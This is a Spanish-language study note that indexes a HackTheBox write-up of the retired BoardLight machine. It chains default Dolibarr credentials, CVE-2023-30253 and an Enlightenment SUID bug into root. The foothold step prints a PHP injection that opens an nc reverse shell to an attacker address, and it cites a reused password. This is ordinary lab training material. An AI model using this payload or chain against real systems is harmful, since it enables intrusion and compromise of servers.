---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/BoardLight"
formato: máquina
leido: 
aliases:
  - HTB BoardLight
  - BoardLight
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-boardlight

## De qué va

Máquina **BoardLight** de HackTheBox (Linux, dificultad Fácil, retirada). Cadena **web → root** por CVEs encadenados: un **vhost** oculta un Dolibarr con **credenciales por defecto**, RCE por **CVE-2023-30253**, credenciales reusadas para SSH, y un **SUID** de Enlightenment (**CVE-2022-37706**) para root.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Objetivo = `board.htb` (`10.10.11.X`); atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (22/80) → vhost `crm.board.htb` (ffuf) → **Dolibarr 17.0.0** con `admin:admin` → **CVE-2023-30253** (RCE por `<?PHP` en una página Website) → www-data → `conf.php` con `serverfun2$2023!!` → **reuso** SSH como `larissa` → SUID **enlightenment_sys** (CVE-2022-37706) → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap` → 22 (SSH), 80 (HTTP). El footer menciona `board.htb` → `/etc/hosts`.
> 2. Fuzzing de vhost: `ffuf -H 'Host: FUZZ.board.htb' -fs 15949` → **`crm.board.htb`**.

^recon

## Foothold — Dolibarr default creds + CVE-2023-30253

> [!warning] Pasos de memoria — verificar contra el box (RCE app-específico, sensible a versión)
> **Técnica:** credenciales por defecto · [[MOC - Reconocimiento web]] · explotación de app conocida (candidato: Dolibarr CVE-2023-30253)
>
> 1. `crm.board.htb` = **Dolibarr 17.0.0**. `admin:admin` entra (credenciales por defecto).
> 2. **CVE-2023-30253**: Dolibarr <17.0.1 filtra PHP si se escribe con mayúsculas raras — `<?PHP` pasa el filtro de `<?php`. En Website → nueva página → "Edit the HTML source" inyecto:
>    ```php
>    <?PHP echo system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.x 4455 >/tmp/f");?>
>    ```
> 3. **Confirma:** reverse shell como `www-data`.

^dolibarr

## Lateral — conf.php → reuso SSH

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] + reuso de contraseña
>
> 1. `cat /var/www/html/crm.board.htb/htdocs/conf/conf.php` → `dolibarrowner:serverfun2$2023!!`.
> 2. Usuario del sistema `larissa` (`/etc/passwd`). **Reuso** de la pass de DB: `ssh larissa@10.10.11.X` → `user.txt`.

^reuse

## Root — SUID enlightenment (CVE-2022-37706)

> [!warning] Pasos de memoria — exploit SUID atado a versión
> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID) · [[MOC - Post-explotación]] (candidato CVE-2022-37706)
>
> 1. `linpeas` marca binarios SUID de Enlightenment en `/usr/lib/.../enlightenment/utils/`. `enlightenment --version` → **0.23.1**.
> 2. **CVE-2022-37706**: `enlightenment_sys` (SUID root, <0.25.4) maneja mal rutas que empiezan con `/dev/..` → LPE. PoC público (`exploit.sh`).
> 3. **Confirma:** `bash exploit.sh` → shell root; `root.txt`.

^suid

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-boardlight`)
- [ ] Candidatos a zettel/fila: **credenciales por defecto** como paso fijo (reincide), **CVE-2023-30253** (Dolibarr RCE por case-bypass de PHP) y **CVE-2022-37706** (enlightenment SUID LPE).

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). BoardLight es "cadena de CVEs de versión": default creds → CVE de app → reuso → CVE de SUID. El único paso transferible y atemporal es el **reuso de credencial** del `conf.php`; el resto caduca con los parches (de ahí los `[!warning]`). Datos del box son de un retirado público: no es dato de cliente.
